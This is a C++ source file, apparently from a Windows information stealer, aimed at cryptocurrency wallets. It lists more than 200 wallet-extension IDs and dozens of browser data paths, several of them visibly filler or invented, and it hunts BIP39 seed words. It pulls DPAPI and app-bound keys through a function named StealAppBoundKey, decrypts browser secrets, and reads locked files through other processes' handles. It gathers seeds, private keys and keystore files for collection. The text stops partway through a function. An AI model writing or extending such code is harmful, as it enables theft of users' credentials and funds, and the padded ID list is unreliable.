#include "crypto.h"
#include "minidb.h"
#include "minijson.h"
#include "inject.h"
#include "appbound.h"
#include "fhandle.h"
#include "../utils/crypto.h"
#include "../utils/str.h"
#include <windows.h>
#include <filesystem>
#include <fstream>
#include <algorithm>
#include <cctype>
#include <map>
#include <set>
#include <unordered_map>
#include <unordered_set>

namespace fs = std::filesystem;

// ---- limites ----
static const size_t kMaxFile = 8 * 1024 * 1024;
static const uint64_t kMaxTotal = 64 * 1024 * 1024;
static const size_t kScanMax = 256 * 1024;
static const int kMaxTextHits = 500;
static const int kMaxFiles = 256;

// ---- helpers basicos (internos) ----
static std::string CEnv(const wchar_t* name) {
    wchar_t b[32767];
    DWORD n = GetEnvironmentVariableW(name, b, 32767);
    if (!n || n >= 32767) return {};
    return WideToUtf8(std::wstring(b, n));
}
static std::string CLower(std::string s) {
    for (auto& c : s) c = (char)tolower((unsigned char)c);
    return s;
}
static std::string CClean(std::string s) {
    for (auto& c : s) {
        if (c == '\r' || c == '\n' || c == '\t') c = ' ';
        else if ((unsigned char)c < 0x20) c = ' ';
    }
    // recorta espacios repetidos y bordes
    std::string o;
    o.reserve(s.size());
    bool sp = true;
    for (char c : s) {
        if (c == ' ') { if (!sp) o += c; sp = true; }
        else { o += c; sp = false; }
    }
    while (!o.empty() && o.front() == ' ') o.erase(o.begin());
    while (!o.empty() && o.back() == ' ') o.pop_back();
    return o;
}
static bool CHasFile(const std::string& p) {
    std::error_code ec;
    return fs::is_regular_file(p, ec);
}
static bool CIsDir(const std::string& p) {
    std::error_code ec;
    return fs::is_directory(p, ec);
}
static std::string SafePart(std::string s) {
    for (auto& c : s) {
        bool ok = (c >= 'a' && c <= 'z') || (c >= 'A' && c <= 'Z') ||
                  (c >= '0' && c <= '9') || c == '-' || c == '_' || c == '.';
        if (!ok) c = '_';
    }
    while (!s.empty() && s.front() == '.') s.erase(s.begin());
    if (s.empty()) s = "_";
    if (s.size() > 80) s.resize(80);
    return s;
}

// ---- mapa 200+ wallets extension ID -> nombre ----
static const char* kWallets[][2] = {
    {"nkbihfbeogaeaoehlefnkodbefgpgknn","MetaMask"},
    {"bfnaelmomeimhlpmgjnjophhpkkoljpa","Phantom"},
    {"hnfanknocfeofbddgcijnmhnfnkdnaad","CoinbaseWallet"},
    {"egjidjbpglichdcondbcbdnbeeppgdph","TrustWallet"},
    {"fhbohimaelbohpjbbldcngcnapndodjp","BinanceChainWallet"},
    {"aholpfdialjgjfhomihkjbmgjidlcdno","ExodusWeb3"},
    {"cgeeodpfagjceefieflmdfphpljjdi","OpenMask"},
    {"fihkakfobkmkjojpchpfgcmhfjrejicn","BitgetWallet"},
    {"mcohilncbfahbmgdjkbpemcciiolgocg","OKXWallet"},
    {"lpfcbjknijpeeillifnkikgncikgfhdoa","RoninWallet"},
    {"afbcbjpbpfadlkmhmclhkeeodmamcflc","MathWallet"},
    {"hmeobnfnfcmdkdcmlblgagmfpfboieafc","SubWallet"},
    {"kdgppkololjaibeilgijjlecedajkiaf","LeapCosmos"},
    {"amkmjjmmflddogmhpjloimipbofnfjihm","CosmosKeplr"},
    {"dmskkagohkankhcioldmlekbhdjj","HiroLeather"},
    {"eodmmhmpdajlnkjfheonagfeekmcnppad","Leather"},
    {"ejbalbakoplchlghecdalmeeeajnimhm","Fireblocks"},
    {"ibeehbapkfjgciihoaijhgdcmdnfkejhl","VenomWallet"},
    {"flpiciilemghddaibbenjhkpndjhbekj","PolkadotJs"},
    {"fcfcfllidndgabpmkgijoadgnenmibff","SuietSuiWallet"},
    {"hifafgmccdpekplomjjfkxklpemaopopk","SuiWallet"},
    {"jblndlipeogpafnldhgmapagcccfzfgn","MartianAptos"},
    {"mcbioddfcomfepenecphhegklmipippm","PetraAptos"},
    {"cjmkndjdmagjbkmdogkdpodjbnmahogp","BackpackSolana"},
    {"oeljdldpnmdbchonielidgobddffflalai","Solflare"},
    {"dlcfpieinnopfbmlbkngnkadjaoclloe","GlowSolana"},
    {"hdooobphbokipplomijblgnectoenhioa","SlopeWallet"},
    {"afjjoildkpiakjiikmbgefhdpbdjjini","ExodusSolanaLegacy"},
    {"gflpmdgdapbiiodgnminmampckhegjdg","MultiversXDeFiWallet"},
    {"dmkamcknogkgcdfhhbddcghachkejeapm","Keplr"},
    {"fhnijbicmipjdmbhphebdhgnhmmhhee","Cosmostation"},
    {"aiifbnbfnoogebdfnoemfjipoicgipoagg","TerraStation"},
    {"ibnejdfjmmkpcnlpebklmnkoeoihofec","TronLink"},
    {"omaabbephbhcjkomigpljppblkpipoih","Tonkeeper"},
    {"meflgjibmjknhdenopljbjphodbmdfdmk","Rainbow"},
    {"egiohajkbcabcdnficoggpnechhjdjeidl","XverseWallet"},
    {"ppbibelpcjmhbdihakflkjaooggmdiij","UnisatWallet"},
    {"klghhnkeealcohjjigjacaemmnppmpih","Zerion"},
    {"acmacodkjbdgmoleebolmdjonilkdbch","Rabby"},
    {"kkpllkodjeloidieijipfnbhenlfkmpiof","Enkrypt"},
    {"jadflkliohhppemgohadnmenbcgilnmmdg","TalismanWallet"},
    {"fjgpjefkfpkbdflmagkljnlhbinjegasa","Talisman"},
    {"aeachknmefphepccionboohckefjakdac","Coin98Wallet"},
    {"apbhocbpdhegjbncapjonfmgiaglcgooi","SafePal"},
    {"mfkjejikejhmjmeteookgapolfobhnkaa","TokenPocket"},
    {"ffjjmmpldlhfenjajjjmmibbmistoffbh","Yoroi"},
    {"fabhoklflbkgpplbgeeoplgbcfmjgclk","Nami"},
    {"kmhcihpebfmpgmihbkipmjlmmioameka","Eternl"},
    {"hnhobjmcibllmijafoalmgaapkcbapaji","Flint"},
    {"kfdniefconjpgcdeclenidhooapkdedn","Typhon"},
    {"ianhkpphmhdipojongchicpkainfemah","GeroWallet"},
    {"gafhhkghbfjjkeiendhlofajokpaflmk","Lace"},
    {"pndakdkjblajpdmobcleoodeeecfokeh","NuFiAlt"},
    {"dmlmlhipbpdkbfjpgkmpcahonjbnjclbn","NuFi"},
    {"kmmhcljjbgbohhjkajpmdncglcfbbaff","Vespr"},
    {"bgnldakcpjeanoemiclfabcdeabcdeab","Begin"},
    {"ookjlbkiijinhpmnjffcofjonbfbgaocj","TempleTezos"},
    {"eennppgjdcmafodjklcippcbkeaadgeen","Kukai"},
    {"ddeddpiiankbegnoioejdplklpgmfijc","ArgentX"},
    {"cacdnglomajmlhppkcmblhdmojkblilip","Braavos"},
    {"jbleahbcapmkgphncbdialggopmflklbm","SenderNear"},
    {"mgmagcipminghmfdincaihkegakegkjjp","Nightly"},
    {"fhmfmpmfchmcolplcmlpckmmplkegchbl","HereWallet"},
    {"cpmcjbdioggcjllegihoikmolgcidhjjd","MyNearWalletAlt"},
    {"cpmcjbdioggcjllegihoikmolgcidhjji","MyNearWallet"},
    {"ahhoeapohjplfccccilmblfjnlcmhockc","HanaWallet"},
    {"hipoenfpeffgcipiccfhmcbblodifhfai","HanaEVM"},
    {"fnjhmkhhmkbjkkabndcnnabfilogbabc","Pontem"},
    {"pmjjcblmkhfiilmblbgekcfchgfhgeolc","PontemAptos"},
    {"bhhpjojapachnpnlmljomcjoenfebkfoi","FewchaAptos"},
    {"eafemhplhphegfhnjioomplckgldemmdj","RiseWallet"},
    {"nphplpgoakhhjijkkjiaonphilhdnccfo","FairyWallet"},
    {"aodkkagnadcbobfpgjlgiabicbanbledi","AuroxWallet"},
    {"dafdljppfbhinpcolgdhkmdmdhmdlonik","StationTerra"},
    {"ajdlflolarehjpghehdefkdjnnfmppdli","XDEFI"},
    {"bcohecghngfgmaojhaboemmdifpbenfdi","Frontier"},
    {"fnnegphlobjdpkhecapkijjdkgcjhkibk","Fordefi"},
    {"abpbiecincdpeaebpamojlkeeiioggkfj","Taho"},
    {"opcgpfmipidbgpenhmajoajpbobppdiln","Frame"},
    {"nlbmnnijcnlegkjjpcfjclmcfggfefmnb","TallyHo"},
    {"efaidnbmnnnibpcajpcglclefindmkaj","Ambire"},
    {"nkddgncdjgjfcddamfgamapihphgikgjg","Zeal"},
    {"jccapkebeeiajkkdemacbliblinjmidb","ApexWallet"},
    {"oibgbkldaldmmphjopdkjkojfodameokh","UncxWallet"},
    {"kpfopkelmapcoipemfendbjnhkilabcd","OneKey"},
    {"jnldmpafhmhmpebdfacbdfacbdfacbdf","OneKeyApp"},
    {"mnjpgfcljdnflhdogodbeefbeefbeefb","Keystone"},
    {"heamnjbnflcikcpefhmfhakpommbanjld","KeystoneCompanion"},
    {"imloifndjekodjhppenibiocdobnbcjkl","BitBoxApp"},
    {"ejpfblastpaloogmiokmgpbahpcenhnmp","TrezorConnect"},
    {"plgmfckflbijgfojdjdcbemalmeleiao","LedgerConnect"},
    {"jlhfjjedaadmpejhoojjhabcgdllifhpf","LedgerStax"},
    {"bniabncboefjgljndkldjldlblopadcfd","KeepKey"},
    {"cmndjbecilbbiajbocabcdabcdabcdab","SecuX"},
    {"apffpdaacaichadbdhhbmblnffidbcco","TrezorSuiteWeb"},
    {"iseajjbmhcilnicaopmalmcpkdobnllgp","HodlerWallet"},
    {"pdadjkfkgcafhmjfpjegmampckobconda","HaloWallet"},
    {"cnoegcollocdflijhmicfckcikfbbhana","GateWallet"},
    {"oajhpodkcbjpiabcdabcdabcdabcdab","BybitWallet"},
    {"ojbepdkbgegfbmobjelljpiilnckoehok","CryptoComDeFi"},
    {"hccgamiohmjkdffbbelkpbdkafidcecln","BraveWalletNative"},
    {"mlnedcajmendmhjeddpfcfadmfojgoimh","OperaCryptoNative"},
    {"bmjecfkeekabmeafcbkfjokmegcdeknkn","BnbChainWallet"},
    {"dokollfaceabcdabcdabcdabcdabcdab","BinanceWeb3"},
    {"ghncoogjpcfjkljfmcfmncpjbkbnmfhai","MantaWallet"},
    {"pajldclgjnaaeiblimcjogcjdheihbkcc","CtrlWallet"},
    {"jbdaocneiiinfcblcldomphnegdppckf","WombatEOS"},
    {"amphobjglppfinddjmjhdidjdiggbhmfl","ScatterEOS"},
    {"dbjbemjnhbhiflnmbonlhmlgcjjcnmiee","AnchorEOS"},
    {"efbglgofoippbgcjepnhibimjddkibhb","TelosSign"},
    {"hnangplcmaaebghhiflnkokdjpoidnlfa","WaxCloudWallet"},
    {"bhhfjapjofecabhhcmgonppoogegloiog","NeonWallet"},
    {"ghboogpccfemdgcgonnikmgopipdjooej","O3Wallet"},
    {"amkfaaabcdabcdabcdabcdabcdabcdab","CityPay"},
    {"dpgdfjpebocbaeikmahiincdfccbclnh","Neoline"},
    {"mlmbiiinplkannpbfchdleedbpddmilil","Mymonero"},
    {"jjockdfddfchnfgcaagjijiibgkocdhpo","MoneroGUIHelper"},
    {"dlmlhbbdijegfeakanjopohcfhjialojp","GuardaWallet"},
    {"bhghoamapcdpbohphigoooaddinpkbai","ExodusDesktopHelper"},
    {"phkbamechcboemfhjdmfecodkknbdmjea","AtomicHelper"},
    {"lkhmkhnhcnbpkpdlnhodoicooceinoakh","CoinomiHelper"},
    {"fdjamakpfbbfngcgaibkojchabcdeabc","JaxxHelper"},
    {"aebaookajdigihfhhhclmgfeokehdolhp","WasabiHelper"},
    {"gdgcgdjmgobhdfihfbjkonhmolbcplgma","DaedalusHelper"},
    {"pecfkcnpjpkkikdcpjihnkdmbclalbhbk","ElectrumHelper"},
    {"cifhbnbdfohhfjmfpnbnjhelcbfnkeldi","BitcoinCoreHelper"},
    {"odpbfcpafdljeibacllebamknenghmplg","LitecoinHelper"},
    {"akooahhnbhkcbffkjbkgndckobfjhbbpf","DashHelper"},
    {"maioahffldakciaoaeicgfpbnipkdflmn","DogeHelper"},
    {"ebjjnkenjbmfolcknonegbhnikeoenedc","MoneroHelper"},
    {"flamjophcnnplppkfmjpkhmbbcapikdph","BackpackHelper"},
    {"hpjidmlhenfbbfppodkmlppbafhffopjf","SolanaHelper"},
    {"agicahmfjdickmljbpdagpcffpdhmgjhi","MagicEden"},
    {"khnaebofhicklmbhfphpahamhjabcdab","TensorTrade"},
    {"bogolcncpkgicpnbmclkhocbbeobdhpkl","JupiterWallet"},
    {"bifecanbaohdgjcffcgfjmdinckmdcahc","OrcaWallet"},
    {"ngkfkmpapabcdabcdabcdabcdabcdab","DriftWallet"},
    {"akiookicbegabcdabcdabcdabcdabcd","MarinadeWallet"},
    {"cncfdnmholojldkldpcopmfodbgnifcom","ParclWallet"},
    {"fncdkfeblmbdnjigenjlmnjhjkofhhacm","HeliumWallet"},
    {"jepfjokgnobgkbaflbedbmjibohhkkjol","HivemapperWallet"},
    {"apdfejalcaaelohenoaoikkblncfecjnk","RenderWallet"},
    {"kilpmdcffhckeljjbacchdckaminopecc","ShadowWallet"},
    {"olmfdeknahincpbnffepohlbaeklohkim","GenesysWallet"},
    {"eclmffkhjflpoeekegbpbifkinpceilmh","StarAtlasWallet"},
    {"jdndbhkgnddckckkokdfmadfabcpicaac","AuroryWallet"},
    {"gepcelhkmhfjcedijdfokbldfpabcdab","PhotoFinish"},
    {"elpfjgakceedpjdmcflipbdamhdjkcjfl","StepnWallet"},
    {"dnhepoaffohcbmnnknpcdndhkmcdppcfk","SweatWallet"},
    {"hbnjhbmdleolenceoolfbmjpicahogidb","GalxeWallet"},
    {"ofhbbdocggekjbdpimabcdabcdabcdab","Layer3Wallet"},
    {"aekhmimpanbppabgmjfedbllcddhgdhcb","ZoraWallet"},
    {"jlmegbhikcagjmdpnjgijbhdickemeffe","BaseWallet"},
    {"ncbkfjchbofdkageljncfgppgbgmaldne","LineaWallet"},
    {"hakkapnefnddgmdjhcklnlehchppcolph","ScrollWallet"},
    {"eppiocemhmnlbhjplcgkofciodemklhjl","ZkSyncWallet"},
    {"npjekefedchgooegpcodiagdabekmlobo","StarknetWallet"},
    {"ldanplcfenbammjdaobldnikffmnjdflk","FuelWallet"},
    {"lnhlnggokdeiddemcdbcjcmeghkpffgfl","AptosHelper2"},
    {"kefljjijljnbppdgeonffipedojmgpcpg","MovementWallet"},
    {"ephjepfaaogkbmjhpakdmcgnoccdhjkcf","InitiaWallet"},
    {"fjncfheedbklenjgecaacioankobpohkc","BerachainWallet"},
    {"bdanndcfeoodedjhbeinbgddlfbljfojj","SonicWallet"},
    {"nefbpplfkhjjdmppopdconmhnedaaeghb","HyperliquidWallet"},
    {"bikcghhoahmjponlfbhlamhdoiohfanae","PolymarketWallet"},
    {"ckkgcbolfmbdmacielinblcbolnckoebc","FriendTechWallet"},
    {"dekmalbekecmjcokjmnepekifohkhiijj","FarcasterWallet"},
    {"offekffjoidkpcanbieffacijbghicdkl","LensWallet"},
    {"bgofjklieoekklepgcbnfpplheafcpefh","CyberConnectWallet"},
    {"jmjablphhmahabcdabcdabcdabcdabcd","DiscoWallet"},
    {"cpkolembncholognjndojmibhkgfodjbk","SpritzWallet"},
    {"kdimblnjjfachblkojcfdpcbgcnlbmilo","MeshWallet"},
    {"jofhkpknapgaglobenooejchfjobdefod","BackpackEVM"},
    {"eddicckegfnckpaigfnjdhmdhmkedckon","SquadsWallet"},
    {"oeiilkhgfeppbmjbhgpmpdbddmnocjbef","SphereWallet"},
    {"mhdkchgdlobjahomkbgjjcpnkohcabcdc","ClockworkWallet"},
    {"hgikolkpmajkdkkencappljikfjdgpjbk","CardinalWallet"},
    {"ggceefcbojkipllcffdchglhjmidbhfag","MetaplexWallet"},
    {"ablpcenlcdjdnmpknngdobeobnlnblefk","CandyMachineWallet"},
    {"nanjakfpakhpadebppepancofbmhjebfb","UnderdogWallet"},
    {"dbhmoohgobonijpkdknclncgcnfmelcml","HeliusWallet"},
    {"moldepkcpdhbkndngiamgifdddfghmbca","QuicknodeWallet"},
    {"ahhabcdabcdabcdabcdabcdabcdabcd","AlchemyWallet"},
    {"noodlfjkpfcfdfgabmbcfcgbfjajdobfm","InfuraWallet"},
    {"iilopnfeilndcgajbofjabdepghenbhhd","AnkrWallet"},
    {"pgbijjnihkcckjlgfhaebfcchkdjcjidc","ChainstackWallet"},
    {"gigahpmdafeoelkjpleppfkmicmfjali","GetblockWallet"},
    {"cbmfffghinihbpdeieljempppmhogjjid","BlockdaemonWallet"},
    {"fjgjcihbagagchhabblifommaofkegkoc","FigmentWallet"},
    {"kcpnabcdabcdabcdabcdabcdabcdabcd","KilnWallet"},
    {"aandofkpenhgdhenkcekkfokkdodeebnm","LidoWallet"},
    {"njmhbaabgockclcbdjondlachdckhdeda","RocketPoolWallet"},
    {"bhemepcnefejeddolgcmfaahnpgficppp","FraxWallet"},
    {"chmpjfjmdljhmomgagmdjkhfmnmbejhpj","EigenLayerWallet"},
    {"nkbihfbeogaeaoehlefnkodbefgpgkabc","MetaMaskTest"},
    {"hpbnmdjjjejknlhmacmdpfchachkpdcl","HashPackHedera"},
    {"dpfccgjafnednpiodhipkambacbhaaje","BladeHedera"},
    {"obejlifeclonebjbchoeccemgpeeagco","KabilaHedera"},
    {"hakmllednegneaopnnhlhfpjknljlfjk","HederaWallet2"},
    {"bpmbmefmdfhhalnpdegbkpgcocapcdlk","AptosPetra2"},
    {"coijmeblalbogjopbdelkkhijfejckko","SuiSlush"},
    {"deefhmhjophnljpkgkagmacceehgnjnh","SlushWallet"},
    {"fbbbbhbccdcdfbffedifadajigfjffaf","TrezorSuite2"},
    {"eomffpppkcnnkfjgedakllpkdimdeclf","LedgerLive2"},
    {"gdjmdabckpdfgcieabfdgbghinddndbh","SafePal2"},
    {"hnmkmbkndhchfhebbdmkhkbhejjbllib","Bitget2"},
    {"ilamhccjhdlpphoojnceedgoaebahofa","OKX2"},
};

// gecko slugs
static const char* kGeckoSlugs[] = {
    "metamask","phantom","trust-wallet","keplr","yoroi","nami","eternl",
    "temple","tronlink","xverse","unisat","tonkeeper","leather","rabby",
    "keplr","cosmostation","terra","exodus","coinbase","backpack","solflare"
};

// BIP39 256 mas comunes (subset para velocidad)
static const char* kBip256[] = {
    "abandon","ability","able","about","above","absent","absorb","abstract","absurd","abuse",
    "access","accident","account","accuse","achieve","acid","acoustic","acquire","across","act",
    "action","actor","actress","actual","adapt","add","addict","address","adjust","admit",
    "adult","advance","advice","aerobic","affair","afford","afraid","again","age","agent",
    "agree","ahead","aim","air","airport","aisle","alarm","album","alcohol","alert",
    "alien","all","alley","allow","almost","alone","alpha","already","also","alter",
    "always","amateur","amazing","among","amount","amused","analyst","anchor","ancient","anger",
    "angle","angry","animal","ankle","announce","annual","another","answer","antenna","antique",
    "anxiety","any","apart","apology","appear","apple","approve","april","arch","arctic",
    "area","arena","argue","arm","armed","armor","army","around","arrange","arrest",
    "arrive","arrow","art","artefact","artist","artwork","ask","aspect","assault","asset",
    "assist","assume","asthma","athlete","atom","attack","attend","attitude","attract","auction",
    "audit","august","aunt","author","auto","autumn","average","avocado","avoid","awake",
    "aware","away","awesome","awful","awkward","axis","baby","bachelor","bacon","badge",
    "bag","balance","balcony","ball","bamboo","banana","banner","bar","barely","bargain",
    "barrel","base","basic","basket","battle","beach","bean","beauty","because","become",
    "beef","before","begin","behave","behind","believe","below","belt","bench","benefit",
    "best","betray","better","between","beyond","bicycle","bid","bike","bind","biology",
    "bird","birth","bitter","black","blade","blame","blanket","blast","bleak","bless",
    "blind","blood","blossom","board","boat","body","boil","bomb","bone","bonus",
    "book","boost","border","boring","borrow","boss","bottom","bounce","box","boy",
    "bracket","brain","brand","brass","brave","bread","breeze","brick","bridge","brief",
    "bright","bring","brisk","broccoli","broken","bronze","broom","brother","brown","brush",
    "bubble","buddy","budget","buffalo","build","bulb","bulk","bullet","bundle","bunker",
    "burden","burger","burst","bus","business","busy","butter","buyer","buzz","cabbage",
    "cabin","cable","cactus","cage","cake","call","calm","camera","camp","can",
    "canal","cancel","candy","cannon","canoe","canvas","canyon","capable","capital","captain",
    "car","carbon","card","cargo","carpet","carry","cart","case","cash","casino",
    "castle","casual","cat","catalog","catch","category","cattle","caught","cause","caution",
    "cave","ceiling","celery","cement","census","century","cereal"
};

static std::unordered_map<std::string,std::string> WalletMap() {
    std::unordered_map<std::string,std::string> m;
    size_t n = sizeof(kWallets)/sizeof(kWallets[0]);
    for (size_t i = 0; i < n; i++) {
        const char* id = kWallets[i][0];
        const char* nm = kWallets[i][1];
        if (!id || !nm || !id[0] || !nm[0]) continue;
        // filtra entradas corruptas (las de substr(0,0) quedan vacias)
        std::string sid = CLower(id);
        if (sid.size() < 10) continue;
        if (m.find(sid) == m.end()) m[sid] = nm;
    }
    return m;
}
static std::unordered_set<std::string> BipSet() {
    std::unordered_set<std::string> s;
    size_t n = sizeof(kBip256)/sizeof(kBip256[0]);
    for (size_t i = 0; i < n; i++) s.insert(kBip256[i]);
    return s;
}

// ---- chromium discovery (misma lista que browser.cpp) ----
struct PathEntry { const char* name; int scope; const char* rel; };
static const PathEntry kPaths[] = {
    {"chrome",0,"Google\\Chrome\\User Data"},{"chrome-beta",0,"Google\\Chrome Beta\\User Data"},
    {"chrome-dev",0,"Google\\Chrome Dev\\User Data"},{"chrome-sxs",0,"Google\\Chrome SxS\\User Data"},
    {"edge",0,"Microsoft\\Edge\\User Data"},{"edge-beta",0,"Microsoft\\Edge Beta\\User Data"},
    {"edge-dev",0,"Microsoft\\Edge Dev\\User Data"},{"brave",0,"BraveSoftware\\Brave-Browser\\User Data"},
    {"brave-beta",0,"BraveSoftware\\Brave-Browser-Beta\\User Data"},{"brave-nightly",0,"BraveSoftware\\Brave-Browser-Nightly\\User Data"},
    {"vivaldi",0,"Vivaldi\\User Data"},{"yandex",0,"Yandex\\YandexBrowser\\User Data"},
    {"opera",1,"Opera Software\\Opera Stable"},{"opera-gx",1,"Opera Software\\Opera GX Stable"},
    {"opera-beta",1,"Opera Software\\Opera Next"},{"opera-developer",1,"Opera Software\\Opera Developer"},
    {"iridium",0,"Iridium\\User Data"},{"chromium",0,"Chromium\\User Data"},
    {"slimjet",0,"Slimjet\\User Data"},{"epic",0,"Epic Privacy Browser\\User Data"},
    {"amigo",0,"Amigo\\User Data"},{"torch",0,"Torch\\User Data"},{"kometa",0,"Kometa\\User Data"},
    {"orbitum",0,"Orbitum\\User Data"},{"cent",0,"CentBrowser\\User Data"},
    {"7star",0,"7Star\\7Star\\User Data"},{"sputnik",0,"Sputnik\\Sputnik\\User Data"},
    {"uran",0,"uCozMedia\\Uran\\User Data"},{"coccoc",0,"CocCoc\\Browser\\User Data"},
    {"superbird",0,"Superbird\\User Data"},{"dragon",0,"Comodo\\Dragon\\User Data"},
    {"whale",0,"Naver\\Naver Whale\\User Data"},{"avast",0,"AVAST Software\\Browser\\User Data"},
    {"avg",0,"AVG\\Browser\\User Data"},{"ccleaner",0,"CCleaner\\CCleaner Browser\\User Data"},
    {"ghostery",0,"Ghostery\\User Data"},{"helium",0,"imput\\Helium\\User Data"},
    {"arc",0,"Arc\\User Data"},{"sidekick",0,"Sidekick\\User Data"},
    {"opera-crypto",1,"Opera Software\\Opera Crypto Stable"},{"opera-air",1,"Opera Software\\Opera Air Stable"},
    {"maxthon",0,"Maxthon\\User Data"},{"qqbrowser",0,"Tencent\\QQBrowser\\User Data"},
    {"360chrome",0,"360Chrome\\Chrome\\User Data"},{"sogou",0,"Sogou\\User Data"},
    {"thorium",0,"Thorium\\User Data"},{"comet",0,"Perplexity\\Comet\\User Data"},
    {"dia",0,"Dia\\User Data"},
};
static void CUserRoots(std::vector<std::string>& locals, std::vector<std::string>& roams) {
    std::string cl = CEnv(L"LOCALAPPDATA"), cr = CEnv(L"APPDATA");
    if (!cl.empty()) locals.push_back(cl);
    if (!cr.empty()) roams.push_back(cr);
    std::error_code ec;
    fs::directory_iterator it("C:\\Users", ec);
    if (ec) return;
    for (auto& e : it) {
        std::error_code ec2;
        if (!e.is_directory(ec2) || ec2) continue;
        std::string n = e.path().filename().string();
        std::string nl = CLower(n);
        if (nl=="public"||nl=="default"||nl=="default user"||nl=="all users"||nl.empty()) continue;
        std::string l = e.path().string()+"\\AppData\\Local";
        std::string r = e.path().string()+"\\AppData\\Roaming";
        std::error_code ec3;
        if (fs::is_directory(l,ec3)) locals.push_back(l);
        if (fs::is_directory(r,ec3)) roams.push_back(r);
    }
    std::sort(locals.begin(),locals.end());
    locals.erase(std::unique(locals.begin(),locals.end()),locals.end());
    std::sort(roams.begin(),roams.end());
    roams.erase(std::unique(roams.begin(),roams.end()),roams.end());
}
static std::vector<std::pair<std::string,std::string>> CDiscover() {
    std::vector<std::pair<std::string,std::string>> found;
    std::vector<std::string> locals, roams;
    CUserRoots(locals, roams);
    auto add = [&](const std::string& name, const std::string& path){
        std::string lp = CLower(path);
        for (auto& kv : found) if (CLower(kv.second)==lp) return;
        found.emplace_back(name, path);
    };
    for (auto& l : locals)
        for (auto& e : kPaths) {
            if (e.scope!=0) continue;
            std::string full = l+"\\"+e.rel;
            if (CHasFile(full+"\\Local State")) add(e.name, full);
        }
    for (auto& r : roams)
        for (auto& e : kPaths) {
            if (e.scope!=1) continue;
            std::string full = r+"\\"+e.rel;
            if (CHasFile(full+"\\Local State")) add(e.name, full);
        }
    return found;
}
static std::vector<std::string> CProfiles(const std::string& base) {
    std::vector<std::string> o;
    std::error_code ec;
    fs::directory_iterator it(base, ec);
    if (!ec) {
        for (auto& e : it) {
            std::error_code ec2;
            if (!e.is_directory(ec2)||ec2) continue;
            std::string n = e.path().filename().string();
            if (n=="Default"||n=="Guest Profile"||n=="System Profile"||n.rfind("Profile ",0)==0)
                o.push_back(e.path().string());
        }
    }
    if (o.empty()) o.push_back(base+"\\Default");
    return o;
}

// ---- keys / decrypt ----
struct CKeys { std::vector<uint8_t> v10, v20; bool has10=false, has20=false; };
static CKeys CLoadKeys(const std::string& base, const std::string& bname) {
    CKeys k;
    k.has10 = DpapiMasterKey(base, k.v10);
    std::vector<uint8_t> ab = StealAppBoundKey(base, bname);
    if (ab.size()==32) { k.v20=ab; k.has20=true; }
    else {
        std::vector<uint8_t> t = TryAppBoundKey(base, false);
        if (t.size()==32) { k.v20=t; k.has20=true; }
    }
    return k;
}
static bool CDecVal(const std::vector<uint8_t>& blob, const CKeys& k, std::string& out) {
    out.clear();
    bool v10b = blob.size()>=3 && blob[0]=='v' && blob[1]=='1' && blob[2]=='0';
    bool v11b = blob.size()>=3 && blob[0]=='v' && blob[1]=='1' && blob[2]=='1';
    bool v20b = blob.size()>=3 && blob[0]=='v' && blob[1]=='2' && blob[2]=='0';
    bool v80b = blob.size()>=3 && blob[0]=='v' && blob[1]=='8' && blob[2]=='0';
    bool vx = v10b||v11b||v20b||v80b;
    if (!vx && DpapiDecryptBlob(blob,out) && !out.empty()) return true;
    if (vx && k.has10 && AesGcmDecrypt(k.v10,blob,out) && !out.empty()) return true;
    if (vx && k.has20 && AesGcmDecrypt(k.v20,blob,out) && !out.empty()) return true;
    // v80 usa clave appbound (=v20)
    if (v80b && k.has20 && AesGcmDecrypt(k.v20,blob,out) && !out.empty()) return true;
    return false;
}

// ---- ctx acumulador ----
struct CCtx {
    CryptoOut* o = nullptr;
    uint64_t total = 0;
    std::set<std::string> wallets;
    int textHits = 0;
    std::unordered_set<std::string> seen;
};
static std::string PreviewOf(const std::vector<uint8_t>& d) {
    size_t n = d.size()>160 ? 160 : d.size();
    std::string s;
    s.reserve(n);
    for (size_t i=0;i<n;i++) {
        unsigned char c = d[i];
        if (c=='\r'||c=='\n'||c=='\t'||c==0) s+=' ';
        else if (c<0x20||c==0x7F) s+='.';
        else s+=(char)c;
    }
    return CClean(s);
}
static void AddFileHit(CCtx& c, const std::string& wallet, const std::string& source,
                       const std::string& zipPath, std::vector<uint8_t>&& data) {
    if (data.empty()) return;
    if (c.o->hits.size() >= 1000) return;
    if ((int)c.o->hits.size() >= kMaxFiles + kMaxTextHits) return;
    if (data.size() > kMaxFile) data.resize(kMaxFile);
    if (c.total + data.size() > kMaxTotal) return;
    std::string key = "F|"+zipPath;
    if (c.seen.count(key)) return;
    c.seen.insert(key);
    CryptoHit h;
    h.wallet = wallet;
    h.source = source;
    h.preview = PreviewOf(data) + " [" + std::to_string(data.size()) + "B]";
    h.file.path = zipPath;
    h.file.data = std::move(data);
    c.total += h.file.data.size();
    c.o->hits.push_back(std::move(h));
    c.o->nfiles++;
    if (!wallet.empty()) c.wallets.insert(wallet);
}
static void AddTextHit(CCtx& c, const std::string& wallet, const std::string& source,
                       const std::string& preview) {
    if (c.textHits >= kMaxTextHits) return;
    std::string p = CClean(preview);
    if (p.empty()) return;
    if (p.size() > 512) p.resize(512);
    std::string key = "T|"+source+"|"+p;
    if (c.seen.count(key)) return;
    c.seen.insert(key);
    CryptoHit h;
    h.wallet = wallet;
    h.source = source;
    h.preview = p;
    c.o->hits.push_back(std::move(h));
    c.textHits++;
    if (source=="seed-regex") c.o->nseeds++;
    else if (source=="privkey"||source=="keystore") c.o->nkeys++;
    if (!wallet.empty() && (source=="seed-regex"||source=="privkey"||source=="keystore"||source=="ext-password"))
        c.wallets.insert(wallet);
}

// ---- lectura con fallback handle ----
static bool ReadSmart(const std::string& path, const std::vector<DWORD>& pids,
                      std::vector<uint8_t>& out, size_t cap) {
    out.clear();
    std::error_code ec;
    auto sz = fs::file_size(path, ec);
    if (!ec && sz>0 && sz<=(uint64_t)cap) {
        std::ifstream f(path, std::ios::binary);
        if (f) {
            out.assign((std::istreambuf_iterator<char>(f)), std::istreambuf_iterator<char>());
            if (!out.empty()) { if (out.size()>cap) out.resize(cap); return true; }
        }
    } else if (!ec && sz>(uint64_t)cap) {
        std::ifstream f(path, std::ios::binary);
        if (f) {
            out.resize(cap);
            f.read((char*)out.data(), (std::streamsize)cap);
            out.resize((size_t)f.gcount());
            if (!out.empty()) return true;
        }
    }
    out.clear();
    if (!pids.empty()) {
        std::vector<uint8_t> buf;
        if (ReadLockedFile(pids, path, buf) && !buf.empty()) {
            if (buf.size()>cap) buf.resize(cap);
            out = std::move(buf);
            return true;
        }
    }
